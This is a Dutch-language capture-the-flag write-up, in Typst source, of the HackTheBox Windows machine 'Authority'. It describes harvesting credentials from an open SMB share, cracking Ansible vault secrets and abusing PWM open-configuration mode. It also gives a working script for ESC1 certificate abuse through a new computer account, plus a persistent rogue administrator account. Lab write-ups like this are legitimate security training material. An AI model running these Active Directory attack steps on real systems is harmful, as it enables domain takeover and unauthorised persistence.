#import "/template.typ": article

#document(
  "/writeups/authority.html",
  title: "Authority",
  date: datetime(year: 2026, month: 10, day: 29),
  keywords: ("windows", "medium"),
)[
  #show: article

  Een windows machine, voor deze machine zijn geen credentials aangeleverd en
  dit is dus een volledig blinde pentest. Na enumeratie vallen de volgende
  dingen op:

  - `nxc` geeft het `authority.htb` domein
  - Er draait op HTTP de standaard IIS server
  - Guest authenticatie werkt voor SMB

  = Development share

  Als guest kan ik bij deze share en hier lijkt data in te staan voor `Ansible`
  automatisering. Door de bestanden zoekend kom ik de volgende credentials
  tegen, alle nog niet getest:

  - `administrator:Welcome1` voor winrm
  - `admin:T0mc@tAdm1n` voor tomcat manager-gui rol
  - `robot:T0mc@tR00t` voor tomcat manager-script rol
  - Verwijzingen naar een `.vault` maar dit bestand staat niet in de share
  - Een aantal encrypted keys in een `main.yml`

  ```yml
  pwm_admin_login: !vault |
    $ANSIBLE_VAULT;1.1;AES256
    3266<SNIP>3438

  pwm_admin_password: !vault |
    $ANSIBLE_VAULT;1.1;AES256
    3135<SNIP>6531

  ldap_uri: ldap://127.0.0.1/
  ldap_base_dn: "DC=authority,DC=htb"
  ldap_admin_password: !vault |
    $ANSIBLE_VAULT;1.1;AES256
    6330<SNIP>3764
  ```

  #quote[
    Met hashcat kraken deze allemaal naar `!@#$%^&*`, maar dit is daarna te
    decrypten met ansible zelf, via `ansible_vault decrypt ...`
  ]

  Eenmaal decrypted krijg ik de volgende credentials:

  - `pwm_admin_login:svc_pwm`
  - `pwm_admin_password:pWm_@dm!N_!23`
  - `ldap_admin_password:DevT3st@123`

  = PWM

  Met `nmap` is ook op poort 8443 een tomcat server te zien. Hiervoor heb ik
  credentials gevonden dus dit lijkt een goede om verder naar te kijken. Als ik
  naar deze pagina navigeer zie ik niet de _tomcat manager ui_ maar een `PWM`
  applicatie die dus op tomcat draait, wel gevalideerd of er een `/manager/html`
  pagina aanwezig is voor een snelle RCE maar dit is niet het geval.

  #quote[
    PWM lijkt op een tool om zelf wachtwoorden te kunnen resetten, nu draait
    deze wel in _open configuration mode_ wat betekend dat iedereen de
    configuratie pagina kan bezoeken.
  ]

  Voor de PWM configuratie pagina is wel een wachtwoord nodig. Nu heb ik wel een
  lijstje aan wachtwoorden gevonden. Na testen blijkt `pWm_@dm!N_!23` het
  wachtwoord voor deze omgeving te zijn. Hier kan ik de configuratie downloaden,
  hier staan meer gegevens in met AES encryptie maar dit lijkt nogal een schijn
  encryptie te zijn.

  De AES key is namelijk de `creation time` die in de configuratie zelf staat.
  En er zijn genoeg python scripts en tools op github te vinden om deze data uit
  te lezen. Na decrypten heb ik de credentials voor een ldap proxy user:
  `svc_ldap:lDaP_1n_th3_cle4r!`.

  Met LDAP kan ik achterhalen wat er allemaal aanwezig is qua gebruikers en
  groepen in de omgeving. Dit blijkt heel weinig te zijn, praktisch alleen
  `Administrator` en `svc_ldap`. Met testen wat de `svc_ldap` user zelf kan zie
  ik dat deze user `winrm` rechten heeft en hiermee dus een shell te pakken op
  de box.

  = PrivEsc

  Met `svc_ldap` hebben we de user flag te pakken dus nu kijken hoe ik dit
  verder kunnen uitbuiten naar een system. Snel rondkijken in de standaard
  folders zie ik in `C:\Certs\` een `LDAPs.pfx` staan. Maar dit is
  waarschijnlijk niet eens nodig. Met `certipy-ad` vind ik een certificaat die
  vatbaar is voor `ESC1`. Groot nadeel is dat de enroll rights hier draaien om
  `AUTHORITY.HTB\Domain Computers`, dus niet users.

  Na veel testen en proberen ben ik tot de volgende oplossing gekomen:

  ```bash
  #!/bin/bash

  COMPUTER_NAME="pwn"
  COMPUTER_PASS="Sup3rP@ssword!"

  # Voeg een computer account toe
  impacket-addcomputer 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!' \
      -method LDAPS \
      -computer-name $COMPUTER_NAME \
      -computer-pass $COMPUTER_PASS \
      -dc-ip 10.129.91.253

  # Haal het certificaat op met de credentials van de nieuwe computer
  certipy-ad req -u "$COMPUTER_NAME$" -p $COMPUTER_PASS \
      -dc-ip 10.129.91.253 \
      -ca 'AUTHORITY-CA' \
      -template 'CorpVPN' \
      -upn 'administrator@authority.htb'

  # Losse crt en key bestanden voor `passthecert.py`
  certipy-ad cert -pfx administrator.pfx -nokey -out administrator.crt
  certipy-ad cert -pfx administrator.pfx -nocert -out administrator.key

  # Krijg een LDAP shell
  python3 passthecert.py -action ldap-shell \
      -crt administrator.crt \
      -key administrator.key \
      -domain authority.htb \
      -dc-ip 10.129.91.253
  ```

  Binnen deze LDAP shell ben ik dan administrator en kan ik het volgende doen om
  persistence te krijgen:

  ```
  # add_user freckles
  Attempting to create user in: %s CN=Users,DC=authority,DC=htb
  Adding new user with username: freckles and password: W'%ofAs"/8qdH/| result: OK

  # add_user_to_group freckles Administrators
  Adding user: freckles to group Administrators result: OK
  ```

  Hierna kan ik met `winrm` inloggen als administrator met de, zelf aangemaakte,
  `freckles` gebruiker.
]
